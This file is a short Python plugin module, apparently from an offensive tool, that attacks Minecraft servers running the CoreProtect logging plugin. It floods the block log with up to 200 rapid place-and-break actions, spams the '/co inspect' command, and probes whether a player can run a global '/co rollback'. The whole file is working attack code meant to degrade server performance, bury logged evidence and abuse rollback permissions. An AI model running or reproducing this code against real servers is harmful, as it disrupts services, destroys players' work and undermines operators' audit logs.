#!/usr/bin/env python3
"""CoreProtect log flood + rollback interference."""

from __future__ import annotations

import asyncio
import logging
from typing import Any, Dict

log = logging.getLogger("xylo.plugins.coreprotect")


class CoreProtectFlood:
    def __init__(self, protocol_client: Any, actions: int = 200):
        self.client = protocol_client
        self.actions = actions

    async def run(self) -> Dict[str, Any]:
        flooded = await self._flood_actions()
        inspect = await self._inspect_spam()
        rollback = await self._rollback_probe()
        return {
            "actions_performed": flooded,
            "inspect_results": inspect,
            "rollback_probe": rollback,
        }

    async def _flood_actions(self) -> int:
        count = 0
        try:
            pos = await self.client.get_position()
            if not pos:
                return 0
            x, y, z = pos
            for i in range(self.actions):
                await self.client.try_place_block(x + (i % 5), y, z + (i // 5) % 5)
                await self.client.try_break_block(x + (i % 5), y, z + (i // 5) % 5)
                count += 1
                if i % 20 == 0:
                    await asyncio.sleep(0.05)
        except Exception as e:
            log.debug("flood: %s", e)
        return count

    async def _inspect_spam(self) -> list:
        results = []
        for _ in range(5):
            try:
                resp = await self.client.chat_and_wait("/co inspect", timeout=1.5)
                results.append((resp or "")[:120])
            except Exception:
                pass
            await asyncio.sleep(0.2)
        return results

    async def _rollback_probe(self) -> Dict[str, Any]:
        try:
            resp = await self.client.chat_and_wait("/co rollback u:#global t:1m r:5", timeout=3.0)
            return {"response": (resp or "")[:250]}
        except Exception as e:
            return {"error": str(e)}
